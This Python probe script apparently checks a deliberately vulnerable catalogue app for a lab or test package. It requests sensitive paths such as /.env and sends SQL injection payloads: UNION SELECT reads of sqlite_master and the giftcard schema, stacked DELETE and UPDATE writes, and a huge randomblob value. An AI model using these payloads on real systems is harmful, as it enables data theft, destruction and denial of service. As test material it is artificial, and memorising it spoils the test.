"""Runs inside a helper container on the team network. Standard library only.

    python probe.py BASE_URL baseline   # normal use of the catalogue, before the exploit
    python probe.py BASE_URL observe    # table names from sqlite_master (through the bug)

Prints one JSON object with what it saw; the host-side test asserts on it.
"""
import html
import http.cookiejar
import json
import re
import sys
import urllib.error
import urllib.parse
import urllib.request

FLAG_RE = re.compile(r"FLAG\{")


def fetch(opener, url):
    try:
        r = opener.open(url, timeout=10)
        return r.status, r.read().decode(errors="replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode(errors="replace")


def results(page):
    """(column headers, rows, error message) of a search results page."""
    headers = re.findall(r"<th>([^<]*)</th>", page)
    rows = [[html.unescape(c) for c in re.findall(r"<td>(.*?)</td>", row)]
            for row in re.findall(r"<tr><td>.*?</tr>", page)]
    error = re.search(r'<p class="msg error">(.*?)</p>', page)
    return headers, rows, error.group(1) if error else None


def search(opener, base, q):
    status, page = fetch(opener, f"{base}/?" + urllib.parse.urlencode({"q": q}))
    headers, rows, error = results(page)
    return status, page, {"status": status, "headers": headers, "names": [r[1] for r in rows],
                          "error": error}


def baseline(base):
    out = {}
    jar = http.cookiejar.CookieJar()
    opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(jar))
    pages = {}

    out["healthz"] = list(fetch(opener, f"{base}/healthz"))
    status, index = fetch(opener, f"{base}/")
    pages["/"] = index
    out["index_status"] = status
    out["form_fields"] = re.findall(r'<input[^>]*name="([^"]+)"', index)
    out["all_products"] = results(index)[1]

    out["searches"] = {}
    for q in ["stap", "s", "desk", "100%", "%", "_", "%s", '"', "Visitor's", "nothing-like-this"]:
        _, pages[f"q={q}"], out["searches"][q] = search(opener, base, q)
    out["cookies"] = sorted(c.name for c in jar)

    out["other_paths"] = {}
    for path in ["/admin/", "/static/", "/media/", "/debug/", "/giftcards/", "/does-not-exist",
                 "/.env", "/catalog.sqlite3", "/lab.toml"]:
        status, body = fetch(opener, f"{base}{path}")
        out["other_paths"][path] = status
        pages[path] = body
    out["giftcard_on_any_page"] = [p for p, b in pages.items() if "GC-" in b]
    out["debug_markers"] = [p for p, b in pages.items()
                            if "Traceback" in b or "DEBUG = True" in b or "settings.py" in b]
    out["flag_seen_on"] = [p for p, b in pages.items() if FLAG_RE.search(b)]
    return out


def observe(base):
    opener = urllib.request.build_opener()
    out = {}
    _, _, r = search(opener, base, "zz' UNION SELECT 1, name, type, 2 FROM sqlite_master --")
    out["sqlite_master"] = r["names"]
    _, page, _ = search(opener, base, "zz' UNION SELECT 1, sql, 2, 3 FROM sqlite_master "
                                      "WHERE name = 'catalog_giftcard' --")
    out["giftcard_sql_shown"] = "CREATE TABLE" in page
    # Write attempts through the bug: refused, and nothing changes.
    out["write_attempts"] = {}
    for q in ["zz'; DELETE FROM catalog_product; --",
              "zz'; UPDATE catalog_giftcard SET balance = 0; --"]:
        out["write_attempts"][q] = search(opener, base, q)[2]
    out["products_after"] = len(results(fetch(opener, f"{base}/")[1])[1])
    _, _, r = search(opener, base, "zz' UNION SELECT 1, randomblob(100000000), 2, 3 --")
    out["huge_value"] = r
    out["healthz_after"] = fetch(opener, f"{base}/healthz")[0]
    return out


if __name__ == "__main__":
    base, mode = sys.argv[1].rstrip("/"), sys.argv[2]
    print(json.dumps({"baseline": baseline, "observe": observe}[mode](base)))
